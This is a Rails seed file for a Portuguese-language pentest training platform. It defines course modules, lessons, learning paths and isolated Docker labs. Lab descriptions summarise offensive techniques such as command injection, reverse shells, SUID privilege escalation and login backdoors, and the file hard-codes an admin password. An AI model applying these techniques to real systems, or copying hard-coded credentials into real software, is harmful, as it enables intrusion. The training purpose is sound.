# frozen_string_literal: true

admin = User.find_or_create_by!(email: "admin@effront.gg") do |u|
  u.name = "Admin"
  u.password = "Str0ng!Pass"
  u.password_confirmation = "Str0ng!Pass"
  u.role = :admin
  u.confirmed_at = Time.current
end
Rails.logger.debug { "Admin: #{admin.email}" }

mod_fund = CourseModule.find_or_create_by!(slug: "fundamentos-seguranca") do |m|
  m.title = "Fundamentos de Segurança"
  m.position = 1
end
mod_fund.update!(description: "Princípios de segurança da informação, CIA triad, modelagem de ameaças e metodologias de pentest")

mod_recon = CourseModule.find_or_create_by!(slug: "reconhecimento-enumeracao") do |m|
  m.title = "Reconhecimento e Enumeração"
  m.position = 2
end
mod_recon.update!(description: "Técnicas de OSINT, footprinting, varredura de portas, enumeração de serviços e mapeamento de superfície de ataque")

mod_web = CourseModule.find_or_create_by!(slug: "vulnerabilidades-web") do |m|
  m.title = "Vulnerabilidades Web"
  m.position = 3
end
mod_web.update!(description: "OWASP Top 10, injeção SQL, XSS, CSRF, SSRF, path traversal e exploração de aplicações web")

[
  { slug: "cia-triad", title: "Tríade CIA e Princípios", access_level: :free, duration_minutes: 30, xp: 50 },
  { slug: "tipos-de-atacantes", title: "Tipos de Atacantes e Motivações", access_level: :free, duration_minutes: 25, xp: 40 },
  { slug: "metodologias", title: "Metodologias de Pentest (PTES, OWASP, NIST)", access_level: :essential, duration_minutes: 45, xp: 80 },
  { slug: "legalidade", title: "Aspectos Legais e Éticos", access_level: :free, duration_minutes: 20, xp: 30 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_fund, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

[
  { slug: "osint-fundamentos", title: "OSINT - Fundamentos", access_level: :free, duration_minutes: 40, xp: 60 },
  { slug: "nmap-basico", title: "Nmap - Varredura Básica", access_level: :essential, duration_minutes: 50, xp: 100 },
  { slug: "enumeracao-dns", title: "Enumeração DNS", access_level: :essential, duration_minutes: 35, xp: 70 },
  { slug: "enumeracao-web", title: "Enumeração Web (Gobuster, ffuf)", access_level: :essential, duration_minutes: 45, xp: 80 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_recon, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

[
  { slug: "owasp-top-10", title: "OWASP Top 10 (2021)", access_level: :free, duration_minutes: 60, xp: 100 },
  { slug: "xss", title: "Cross-Site Scripting (XSS)", access_level: :essential, duration_minutes: 50, xp: 90 },
  { slug: "sqli", title: "SQL Injection", access_level: :essential, duration_minutes: 55, xp: 100 },
  { slug: "ssrf", title: "Server-Side Request Forgery (SSRF)", access_level: :complete, duration_minutes: 45, xp: 80 },
  { slug: "idor", title: "Insecure Direct Object Reference (IDOR)", access_level: :essential, duration_minutes: 40, xp: 70 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_web, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

path_fund = LearningPath.find_or_create_by!(slug: "fundamentos-ti-seguranca") do |p|
  p.title = "Fundamentos de TI e Segurança"
  p.description = "Redes, protocolos, Linux, Windows, Docker, proxy e laboratório.\nA base de TI que todo profissional de segurança precisa antes de testar qualquer coisa."
  p.difficulty = :easy
  p.estimated_hours = 15
  p.position = 1
  p.status = :published
end

path_essencial = LearningPath.find_or_create_by!(slug: "seguranca-ofensiva-essencial") do |p|
  p.title = "Segurança Ofensiva Essencial"
  p.description = "Do zero ao primeiro pentest. Fundamentos, reconhecimento, vulnerabilidades web e exploração de infraestrutura.\nTrilha completa com laboratório em cada etapa."
  p.difficulty = :easy
  p.estimated_hours = 25
  p.position = 2
  p.status = :published
end

path_zero = LearningPath.find_or_create_by!(slug: "do-zero-ao-pentest") do |p|
  p.title = "Do Zero ao Pentest"
  p.description = "O caminho completo: de fundamentos de redes até relatório de pentest. Todos os módulos do roadmap em ordem, com laboratório e critério de conclusão em cada etapa.\nPara quem quer construir a base inteira antes de se especializar."
  p.difficulty = :medium
  p.estimated_hours = 40
  p.position = 3
  p.status = :published
end

path_web = LearningPath.find_or_create_by!(slug: "pentest-web") do |p|
  p.title = "Pentest Web"
  p.description = "Foco em aplicações web. OWASP Top 10, XSS, SQLi, SSRF, IDOR, auth bypass e mais.\nCada aula com lab prático em ambiente controlado."
  p.difficulty = :medium
  p.estimated_hours = 25
  p.position = 4
  p.status = :published
end

path_red = LearningPath.find_or_create_by!(slug: "red-team-fundamentals") do |p|
  p.title = "Red Team Fundamentals"
  p.description = "Active Directory, escalada de privilégio, pivoting, pós-exploração e relatório.\nO caminho de quem quer red team ou pentest interno. Exige base sólida nos módulos anteriores."
  p.difficulty = :hard
  p.estimated_hours = 60
  p.position = 5
  p.status = :published
end

path_dfir = LearningPath.find_or_create_by!(slug: "blue-team-dfir") do |p|
  p.title = "Blue Team e DFIR"
  p.description = "Resposta a incidentes, forense digital, threat hunting e detecção.\nO lado defensivo da segurança."
  p.difficulty = :medium
  p.estimated_hours = 20
  p.position = 6
  p.status = :published
end

all_fund = Lesson.where(course_module: mod_fund).order(:slug)
all_recon = Lesson.where(course_module: mod_recon).order(:slug)
all_web = Lesson.where(course_module: mod_web).order(:slug)

# Fundamentos de TI: só módulo fundamentos
position = 0
all_fund.each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_fund, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

# Ofensiva Essencial: recon
position = 0
all_recon.each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_essencial, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

# Do Zero ao Pentest: fund + recon + web (trilha completa)
position = 0
(all_fund + all_recon + all_web).each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_zero, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

# Pentest Web: so web
position = 0
all_web.each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_web, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

mod_infra = CourseModule.find_or_create_by!(slug: "exploracao-infraestrutura") do |m|
  m.title = "Exploração de Infraestrutura"
  m.position = 4
end
mod_infra.update!(description: "Exploração de serviços de rede, Active Directory, pivoting, escalação de privilégios e ataques a infraestrutura")

mod_post = CourseModule.find_or_create_by!(slug: "pos-exploracao") do |m|
  m.title = "Pós-Exploração e Persistência"
  m.position = 5
end
mod_post.update!(description: "Persistência, exfiltração de dados, limpeza de rastros, documentação de findings e redação de relatórios")

mod_net = CourseModule.find_or_create_by!(slug: "redes-protocolos") do |m|
  m.title = "Redes e Protocolos"
  m.position = 6
end
mod_net.update!(description: "Análise de tráfego, sniffing, spoofing, ataques a protocolos de rede e segurança em camada de transporte")

mod_dfir = CourseModule.find_or_create_by!(slug: "forense-resposta") do |m|
  m.title = "Forense e Resposta a Incidentes"
  m.position = 7
end
mod_dfir.update!(description: "Análise forense digital, coleta de evidências, resposta a incidentes, timeline analysis e chain of custody")

# Nota: escalacao-privilegios-linux/windows, pivoting-tunneling removidos (stubs vazios
# redundantes com linux/windows-privilege-escalation e pivoting-movimento-lateral).
[
  { slug: "shells-reversos", title: "Shells Reversos e Bind Shells", access_level: :essential, duration_minutes: 45, xp: 90 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_infra, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

# Nota: persistencia-linux/windows e movimentacao-lateral removidos (stubs vazios
# redundantes com pos-exploracao-persistencia e pivoting-movimento-lateral).
[
  { slug: "evasao-defesas", title: "Evasão de Defesas e AV Bypass", access_level: :complete, duration_minutes: 50, xp: 100 },
  { slug: "exfiltracao-dados", title: "Exfiltração de Dados", access_level: :complete, duration_minutes: 35, xp: 70 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_post, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

[
  { slug: "modelo-osi-tcpip", title: "Modelo OSI e TCP/IP na Prática", access_level: :free, duration_minutes: 35, xp: 50 },
  { slug: "wireshark-analise", title: "Wireshark - Análise de Tráfego", access_level: :essential, duration_minutes: 50, xp: 90 },
  { slug: "arp-spoofing-mitm", title: "ARP Spoofing e Man-in-the-Middle", access_level: :essential, duration_minutes: 45, xp: 80 },
  { slug: "dns-attacks", title: "Ataques DNS (Poisoning, Hijacking)", access_level: :essential, duration_minutes: 40, xp: 70 },
  { slug: "wifi-hacking", title: "Wi-Fi Hacking (WPA/WPA2)", access_level: :complete, duration_minutes: 55, xp: 100 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_net, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

[
  { slug: "analise-logs", title: "Análise de Logs (Linux, Windows, Web)", access_level: :free, duration_minutes: 40, xp: 60 },
  { slug: "forense-memoria", title: "Forense de Memória com Volatility", access_level: :essential, duration_minutes: 50, xp: 90 },
  { slug: "forense-disco", title: "Forense de Disco e Filesystem", access_level: :essential, duration_minutes: 45, xp: 80 },
  { slug: "threat-hunting", title: "Threat Hunting e IOC Analysis", access_level: :complete, duration_minutes: 55, xp: 100 },
  { slug: "siem-deteccao", title: "SIEM e Regras de Detecção", access_level: :complete, duration_minutes: 50, xp: 90 }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_dfir, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = attrs[:access_level]
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.status = :published
  end
end

# -- Link trilhas com aulas --

all_infra = Lesson.where(course_module: mod_infra).order(:slug)
all_post = Lesson.where(course_module: mod_post).order(:slug)

# Red Team Fundamentals: infra + pos-exploracao
position = 0
(all_infra + all_post).each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_red, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

# Additional path items for previously orphaned lessons
Lesson.where(course_module: mod_net).order(:slug)
Lesson.where(course_module: mod_dfir).order(:slug)

{
  path_web => %w[supply-chain-dependency-confusion request-smuggling-cache-poisoning api-graphql-avancado code-review-analise-codigo],
  path_essencial => %w[engenharia-social-phishing automacao-ferramentas-proprias],
  path_fund => %w[modelo-osi-tcpip certificacoes laboratorios-permanentes rotina-e-comunidades trilhas-de-carreira],
  path_red => %w[wifi-hacking arp-spoofing-mitm dns-attacks wireshark-analise],
  path_zero => %w[mobile-iot cloud-aws-azure-gcp containers-kubernetes llm-security-prompt-injection],
  path_dfir => %w[analise-logs threat-hunting siem-deteccao forense-memoria forense-disco evidencias-cadeia-custodia]
}.each do |lp, slugs|
  max_pos = lp.path_items.maximum(:position) || 0
  slugs.each_with_index do |slug, i|
    lesson = Lesson.find_by(slug: slug)
    next unless lesson

    PathItem.find_or_create_by!(learning_path: lp, lesson: lesson) do |pi|
      pi.position = max_pos + i + 1
      pi.required = true
    end
  end
end

mod_crypto = CourseModule.find_or_create_by!(slug: "criptografia-tls-pqc") do |m|
  m.title = "Criptografia, TLS e PQC"
  m.position = 7
end
mod_crypto.update!(description: "Fundamentos de criptografia, TLS/mTLS, PKI, criptografia pós-quântica e ataques criptográficos")

[
  { slug: "entropia-e-aleatoriedade", title: "Entropia e aleatoriedade", xp: 30, duration_minutes: 25 },
  { slug: "aes-modos-operacao", title: "AES e modos de operação", xp: 35, duration_minutes: 30 },
  { slug: "hashing-hmac-prng", title: "Hashing, HMAC e PRNG", xp: 30, duration_minutes: 25 },
  { slug: "lab-ecb-vs-cbc", title: "Lab: ECB vs CBC na prática", xp: 40, duration_minutes: 20, lab: true },
  { slug: "rsa-em-detalhe", title: "RSA em detalhe", xp: 35, duration_minutes: 30 },
  { slug: "diffie-hellman", title: "Diffie-Hellman", xp: 30, duration_minutes: 25 },
  { slug: "curvas-elipticas", title: "Curvas elípticas (ECC)", xp: 35, duration_minutes: 30 },
  { slug: "assinaturas-digitais", title: "Assinaturas digitais", xp: 30, duration_minutes: 25 },
  { slug: "lab-rsa-ecc", title: "Lab: RSA e ECC com OpenSSL", xp: 40, duration_minutes: 20, lab: true },
  { slug: "pki-cadeia-confianca", title: "PKI e cadeia de confiança", xp: 35, duration_minutes: 30 },
  { slug: "handshake-tls", title: "Handshake TLS 1.2 e 1.3", xp: 35, duration_minutes: 30 },
  { slug: "cipher-suites-auditoria", title: "Cipher suites e auditoria", xp: 30, duration_minutes: 25 },
  { slug: "ferramentas-auditoria-tls", title: "Ferramentas de auditoria TLS", xp: 30, duration_minutes: 25 },
  { slug: "tls-fora-do-http", title: "TLS fora do HTTP", xp: 30, duration_minutes: 25 },
  { slug: "lab-auditoria-tls", title: "Lab: Auditoria TLS completa", xp: 40, duration_minutes: 20, lab: true },
  { slug: "padding-oracle-bleichenbacher", title: "Padding oracle e Bleichenbacher", xp: 40, duration_minutes: 30 },
  { slug: "downgrade-freak-logjam", title: "Downgrade, FREAK e Logjam", xp: 35, duration_minutes: 25 },
  { slug: "side-channel-timing", title: "Side-channel e timing attacks", xp: 35, duration_minutes: 25 },
  { slug: "beast-crime-breach", title: "BEAST, CRIME e BREACH", xp: 35, duration_minutes: 25 },
  { slug: "colisao-hash-jwt", title: "Colisão de hash e JWT attacks", xp: 40, duration_minutes: 30 },
  { slug: "lab-padding-oracle", title: "Lab: Padding Oracle Attack", xp: 40, duration_minutes: 20, lab: true },
  { slug: "shor-grover-ameaca-quantica", title: "Shor, Grover e a ameaça quântica", xp: 35, duration_minutes: 25 },
  { slug: "harvest-now-decrypt-later", title: "Harvest Now, Decrypt Later", xp: 30, duration_minutes: 20 },
  { slug: "padroes-nist-pqc", title: "Padrões NIST PQC", xp: 35, duration_minutes: 25 },
  { slug: "migracao-hibrida-pqc", title: "Migração híbrida PQC", xp: 35, duration_minutes: 25 },
  { slug: "pentester-pqc", title: "O pentester e o PQC", xp: 30, duration_minutes: 20 },
  { slug: "lab-handshake-hibrido", title: "Lab: Handshake Híbrido com OpenSSL", xp: 40, duration_minutes: 20, lab: true }
].each do |attrs|
  Lesson.find_or_create_by!(course_module: mod_crypto, slug: attrs[:slug]) do |l|
    l.title = attrs[:title]
    l.access_level = :free
    l.duration_minutes = attrs[:duration_minutes]
    l.xp = attrs[:xp]
    l.lab_type = "guided" if attrs[:lab]
    l.status = :published
  end
end

crypto_json = File.join(__dir__, "seeds", "crypto_content.json")
if File.exist?(crypto_json)
  require "json"
  JSON.parse(File.read(crypto_json)).each do |entry|
    lesson = Lesson.find_by(course_module: mod_crypto, slug: entry["slug"])
    next unless lesson

    LessonVersion.find_or_create_by!(lesson: lesson, git_sha: entry["git_sha"]) do |v|
      v.checksum = entry["checksum"]
      v.content_raw = entry["content_raw"]
      v.content_html = entry["content_html"]
      v.front_matter = entry["front_matter"] || {}
      v.status = :published
    end
  end
end

path_crypto = LearningPath.find_or_create_by!(slug: "criptografia-tls-pqc") do |p|
  p.title = "Criptografia, TLS e PQC"
  p.description = "Da entropia até criptografia pós-quântica. Modos de operação, RSA, curvas elípticas, TLS, ataques criptográficos reais e migração PQC.\nLabs práticos usando openssl e Python."
  p.difficulty = :hard
  p.estimated_hours = 20
  p.position = 6
  p.status = :published
end

all_crypto = Lesson.where(course_module: mod_crypto).order(:slug)
position = 0
all_crypto.each do |lesson|
  position += 1
  PathItem.find_or_create_by!(learning_path: path_crypto, lesson: lesson) do |pi|
    pi.position = position
    pi.required = true
  end
end

# The overview lesson "criptografia-tls-pqc" belongs to mod_avancado but also goes in this path
criptografia_overview = Lesson.find_by(slug: "criptografia-tls-pqc")
if criptografia_overview && !PathItem.exists?(learning_path: path_crypto, lesson: criptografia_overview)
  PathItem.create!(learning_path: path_crypto, lesson: criptografia_overview, position: position + 1, required: true)
end

# Banner (capa) de cada lab, mapeado pela imagem docker. Arquivos ficam em
# web/public/lab-banner/ e sao servidos pelo Nuxt. Imagem sem entrada aqui
# (ex: challenges) cai no fallback visual (glyph da tecnologia).
lab_banners = {
  "vulnerables/web-dvwa" => "/lab-banner/dvwa.webp",
  "bkimminich/juice-shop" => "/lab-banner/juice-shop.webp",
  "webgoat/webgoat" => "/lab-banner/webgoat.webp",
  "effront/lab-target-recon:latest" => "/lab-banner/recon-nmap.webp",
  "effront/lab-target-enumeracao-dns:latest" => "/lab-banner/enumeracao-dns.webp",
  "effront/lab-target-subdominios-superficie:latest" => "/lab-banner/subdominios-e-superficie.webp",
  "effront/lab-target-smb-ldap-snmp:latest" => "/lab-banner/enumeracao-smb-ldap-snmp.webp",
  "effront/lab-target-linux-privesc:latest" => "/lab-banner/linux-privilege-escalation.webp",
  "effront/lab-target-forense-evidencias:latest" => "/lab-banner/forense-evidencias.webp",
  "effront/lab-target-shells-reversos:latest" => "/lab-banner/shells-reversos-e-bind-shells.webp",
  "effront/lab-target-pos-exploracao:latest" => "/lab-banner/pos-exploracao-e-persistencia.webp",
  "effront/lab-target-buffer-overflow:latest" => "/lab-banner/buffer-overflow.webp",
  "effront/lab-target-cve-exploits:latest" => "/lab-banner/cve-exploit-development.webp",
  "effront/lab-target-linux-essencial:latest" => "/lab-banner/linux-essencial.webp",
  "effront/lab-target-cracking:latest" => "/lab-banner/quebra-de-hashes.webp"
}.freeze

[
  {
    docker_image: "vulnerables/web-dvwa",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "DVWA",
    ram_limit: 200,
    exposed_ports: [80],
    description: "Damn Vulnerable Web Application com SQL injection, XSS, CSRF, file upload, command injection e mais",
    difficulty: "easy",
    category: "web",
    tags: %w[sql-injection xss csrf file-upload command-injection],
    technologies: %w[php mysql apache],
    xp_reward: 150,
    learning_objectives: [
      "Explorar SQL injection manual e automatizada",
      "Identificar e explorar XSS refletido e armazenado",
      "Executar comandos via command injection"
    ],
    lab_info: {
      "synopsis" => "Aplicação proposital para treino de OWASP Top 10 clássico.",
      "who_for" => "Iniciantes em pentest web.",
      "skills" => ["Burp Suite", "sqlmap", "análise de parâmetros"]
    }
  },
  {
    docker_image: "bkimminich/juice-shop",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "Juice Shop",
    ram_limit: 300,
    exposed_ports: [3000],
    description: "OWASP Juice Shop, aplicação vulnerável moderna com desafios progressivos cobrindo o OWASP Top 10",
    difficulty: "medium",
    category: "web",
    tags: %w[xss sql-injection jwt broken-access-control ssti],
    technologies: %w[nodejs express angular sqlite],
    xp_reward: 250,
    learning_objectives: [
      "Resolver desafios progressivos do OWASP Top 10",
      "Explorar falhas de controle de acesso e JWT",
      "Encadear vulnerabilidades em uma SPA moderna"
    ],
    lab_info: {
      "synopsis" => "Loja fictícia de sucos repleta de desafios gamificados.",
      "who_for" => "Quem já domina o básico e quer stack moderna.",
      "skills" => ["Burp Suite", "análise de API", "manipulação de JWT"]
    }
  },
  {
    docker_image: "webgoat/webgoat",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "WebGoat",
    ram_limit: 400,
    exposed_ports: [8080, 9090],
    description: "OWASP WebGoat, plataforma de aprendizado guiado com lições interativas sobre vulnerabilidades web",
    difficulty: "easy",
    category: "web",
    tags: %w[xxe deserialization sql-injection path-traversal ssrf],
    technologies: %w[java spring],
    xp_reward: 180,
    learning_objectives: [
      "Seguir lições guiadas sobre vulnerabilidades web",
      "Explorar XXE e desserialização insegura",
      "Compreender a mitigação de cada falha na prática"
    ],
    lab_info: {
      "synopsis" => "Plataforma de aprendizado guiado mantida pela OWASP.",
      "who_for" => "Quem prefere aprender com lições estruturadas.",
      "skills" => ["Burp Suite", "leitura de requisições", "análise de respostas"]
    }
  },
  {
    docker_image: "effront/lab-target-recon:latest",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "Recon Nmap",
    ram_limit: 256,
    exposed_ports: [8080, 2222, 2121, 7777],
    description: "Alvo de reconhecimento com alguns serviços em portas altas para descobrir e " \
                 "enumerar com nmap. Acompanha uma caixa de ferramentas (atacante) com terminal " \
                 "real no navegador, na mesma rede isolada do alvo.",
    difficulty: "foundational",
    category: "recon",
    tags: %w[nmap port-scanning enumeration recon],
    technologies: %w[nmap netcat curl],
    xp_reward: 100,
    learning_objectives: [
      "Descobrir portas e serviços abertos com nmap",
      "Identificar versões e banners de serviço",
      "Enumerar um alvo web (robots.txt e caminhos escondidos)"
    ],
    lab_info: {
      "synopsis" => "Uma caixa com serviços em portas incomuns, esperando ser mapeada.",
      "who_for" => "Quem está começando em reconhecimento e enumeração.",
      "skills" => %w[nmap netcat curl]
    }
  },
  {
    docker_image: "effront/lab-target-enumeracao-dns:latest",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "Enumeração DNS",
    ram_limit: 256,
    exposed_ports: [5333],
    description: "Alvo com um servidor DNS autoritativo da zona acme.local numa porta alta, mal " \
                 "configurado para permitir transferência de zona (AXFR). O aluno enumera os " \
                 "registros e baixa a zona inteira, revelando hosts internos e uma pista escondida. " \
                 "Acompanha a mesma caixa de ferramentas (atacante) com terminal real no navegador.",
    difficulty: "foundational",
    category: "recon",
    tags: %w[dns axfr zone-transfer enumeration recon],
    technologies: %w[dig dns],
    xp_reward: 70,
    learning_objectives: [
      "Consultar registros DNS de uma zona com dig",
      "Identificar que a transferência de zona (AXFR) está liberada",
      "Baixar a zona inteira e mapear os hosts internos revelados"
    ],
    lab_info: {
      "synopsis" => "Um servidor DNS autoritativo que entrega a zona inteira a quem pedir.",
      "who_for" => "Quem está aprendendo enumeração e reconhecimento de rede.",
      "skills" => %w[dig dns axfr]
    }
  },
  {
    docker_image: "effront/lab-target-subdominios-superficie:latest",
    attacker_image: "effront/lab-attacker-subdominios:latest",
    attacker_ram: 512,
    name: "Subdomínios e Superfície",
    ram_limit: 256,
    exposed_ports: [8080],
    description: "Alvo HTTP numa porta alta que responde conteúdo diferente conforme o header " \
                 "Host (hosts virtuais). O site público aparece para qualquer Host, enquanto os " \
                 "subdomínios internos (admin, dev e backup) só surgem no fuzzing de vhost. " \
                 "Acompanha uma caixa de ferramentas (atacante) com terminal real no navegador, " \
                 "com ffuf e gobuster, na mesma rede isolada do alvo.",
    difficulty: "easy",
    category: "recon",
    tags: %w[subdomain-enumeration vhost-fuzzing attack-surface recon],
    technologies: %w[ffuf gobuster curl],
    xp_reward: 120,
    learning_objectives: [
      "Entender hosts virtuais e como o header Host decide a resposta",
      "Enumerar subdomínios e vhosts escondidos com ffuf e gobuster",
      "Mapear a superfície de ataque exposta por hosts internos"
    ],
    lab_info: {
      "synopsis" => "Um servidor que esconde hosts internos atrás do header Host, à espera de fuzzing.",
      "who_for" => "Quem já fez recon de portas e quer mapear a superfície web.",
      "skills" => %w[ffuf gobuster curl dig]
    }
  },
  {
    docker_image: "effront/lab-target-smb-ldap-snmp:latest",
    attacker_image: "effront/lab-attacker-smb-ldap-snmp:latest",
    attacker_ram: 512,
    name: "Enumeração SMB/LDAP/SNMP",
    ram_limit: 256,
    exposed_ports: [1389, 4445, 1161],
    description: "Alvo que expõe serviços corporativos de rede em portas altas para o aluno " \
                 "enumerar, SNMP com community pública revelando sistema, usuários e processos, " \
                 "LDAP com bind anônimo expondo a árvore do diretório e um segredo de conta de " \
                 "serviço, e SMB respondendo à negociação. Acompanha uma caixa de ferramentas " \
                 "(atacante) com snmpwalk, ldapsearch e smbclient, na mesma rede isolada do alvo.",
    difficulty: "foundational",
    category: "recon",
    tags: %w[snmp ldap smb enumeration recon],
    technologies: %w[snmpwalk ldapsearch smbclient],
    xp_reward: 120,
    learning_objectives: [
      "Enumerar SNMP com community pública e ler sysDescr, usuários e processos",
      "Fazer bind anônimo em LDAP e percorrer a árvore do diretório",
      "Identificar segredos expostos por serviços de rede mal configurados"
    ],
    lab_info: {
      "synopsis" => "Serviços corporativos mal configurados entregando dados a quem souber perguntar.",
      "who_for" => "Quem já mapeia portas e quer aprender a enumerar serviços de rede.",
      "skills" => %w[snmpwalk ldapsearch smbclient nmap]
    }
  },
  {
    docker_image: "effront/lab-target-linux-privesc:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "student",
    allow_privilege_escalation: true,
    name: "Linux Privilege Escalation",
    ram_limit: 256,
    exposed_ports: [],
    description: "Alvo Linux onde o aluno abre um terminal real dentro da própria máquina, como " \
                 "usuário sem privilégio (student), e precisa escalar até root explorando um binário " \
                 "com bit SUID mal configurado. O objetivo é virar root e ler a flag protegida em " \
                 "/root/flag.txt. Não há caixa atacante separada, o terminal já abre no alvo.",
    difficulty: "medium",
    category: "privilege-escalation",
    tags: %w[privilege-escalation suid linux post-exploitation],
    technologies: %w[linux bash find],
    xp_reward: 150,
    learning_objectives: [
      "Enumerar binários SUID em um host Linux",
      "Reconhecer um binário SUID explorável (padrão GTFOBins)",
      "Escalar de usuário comum a root e ler um arquivo protegido"
    ],
    lab_info: {
      "synopsis" => "Uma máquina Linux com um binário SUID sobrando, à espera de quem saiba explorá-lo.",
      "who_for" => "Quem já tem shell em um alvo e quer aprender a escalar privilégio.",
      "skills" => %w[linux-privesc suid enumeration]
    }
  },
  {
    docker_image: "effront/lab-target-forense-evidencias:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "analyst",
    allow_privilege_escalation: false,
    name: "Forense - Evidências e Cadeia de Custódia",
    ram_limit: 512,
    exposed_ports: [],
    description: "Estação de análise forense onde o aluno abre um terminal real dentro da própria " \
                 "máquina, como o usuário analyst (sem privilégio), e examina os artefatos de um " \
                 "incidente de exfiltração de dados. O objetivo é preservar a cadeia de custódia " \
                 "(hashes SHA256 das evidências antes de analisar), extrair a credencial que trafega " \
                 "em texto claro na captura.pcap, ler os metadados EXIF da foto, achar o dado oculto " \
                 "anexado à imagem e identificar o arquivo suspeito, cruzando as pistas para confirmar " \
                 "o responsável. Não há exploração nem caixa atacante separada, o terminal já abre na estação.",
    difficulty: "medium",
    category: "digital-forensics",
    tags: %w[forensics chain-of-custody pcap exif post-exploitation],
    technologies: %w[tshark exiftool binwalk sqlite file],
    xp_reward: 120,
    learning_objectives: [
      "Preservar a cadeia de custódia calculando e registrando hashes SHA256 antes da análise",
      "Extrair credenciais em texto claro de uma captura de rede com tshark",
      "Ler metadados EXIF e identificar dados ocultos anexados a uma imagem",
      "Identificar o tipo real de um arquivo pelo conteúdo e inspecionar um banco SQLite"
    ],
    lab_info: {
      "synopsis" => "Uma estação de análise com as evidências de um incidente esperando quem saiba lê-las sem contaminá-las.",
      "who_for" => "Quem quer aprender o básico de forense digital e a disciplina da cadeia de custódia.",
      "skills" => %w[forense cadeia-de-custodia analise-de-pcap metadados-exif]
    }
  },
  {
    docker_image: "effront/lab-target-shells-reversos:latest",
    attacker_image: "effront/lab-attacker-recon:latest",
    attacker_ram: 512,
    name: "Shells Reversos e Bind Shells",
    ram_limit: 256,
    exposed_ports: [9000],
    description: "Alvo com um painel de diagnóstico HTTP numa porta alta, vulnerável a command " \
                 "injection no parâmetro de host. O aluno fica na caixa atacante (com netcat), " \
                 "descobre a injeção, sobe um listener e dispara um shell reverso que o alvo conecta " \
                 "de volta, ou abre um bind shell no alvo e conecta nele, ganhando execução de " \
                 "comandos e lendo o objetivo. Terminal real no navegador, na mesma rede isolada.",
    difficulty: "medium",
    category: "exploitation",
    tags: %w[command-injection reverse-shell bind-shell exploitation],
    technologies: %w[netcat python curl],
    xp_reward: 130,
    learning_objectives: [
      "Identificar e confirmar uma command injection num serviço web",
      "Subir um listener com netcat e disparar um shell reverso do alvo de volta ao atacante",
      "Abrir um bind shell no alvo e conectar nele a partir da caixa atacante"
    ],
    lab_info: {
      "synopsis" => "Um painel de diagnóstico que executa o que você mandar, à espera de um shell.",
      "who_for" => "Quem já mapeia serviços e quer transformar execução de comando em sessão interativa.",
      "skills" => %w[command-injection reverse-shell bind-shell netcat]
    }
  },
  {
    docker_image: "effront/lab-target-pos-exploracao:latest",
    attacker_image: nil,
    attacker_ram: nil,
    terminal_box: "target",
    shell_user: "student",
    allow_privilege_escalation: false,
    name: "Pós-Exploração e Persistência",
    ram_limit: 256,
    exposed_ports: [],
    description: "Alvo Linux já comprometido onde o aluno abre um terminal real dentro da própria " \
                 "máquina, como o usuário sem privilégio student. A missão é de pós-exploração, " \
                 "coletar informação local (usuários, histórico de comandos e um arquivo de " \
                 "configuração com credenciais plantadas), abrir um cofre de backup cifrado para " \
                 "ler a flag e estabelecer persistência observável (chave SSH e backdoor de login). " \
                 "Não há caixa atacante separada, o terminal já abre no alvo e não é preciso escalar.",
    difficulty: "medium",
    category: "post-exploitation",
    tags: %w[post-exploitation persistence looting linux],
    technologies: %w[linux bash openssl ssh],
    xp_reward: 150,
    learning_objectives: [
      "Coletar informação local em um host já comprometido",
      "Encontrar credenciais plantadas em histórico e arquivos de configuração",
      "Estabelecer persistência observável via chave SSH e backdoor de login"
    ],
    lab_info: {
      "synopsis" => "Um host comprometido com credenciais esquecidas e um cofre de backup à espera de quem souber procurar.",
      "who_for" => "Quem já conseguiu um shell e quer aprender pós-exploração e persistência.",
      "skills" => %w[post-exploitation persistence looting linux]
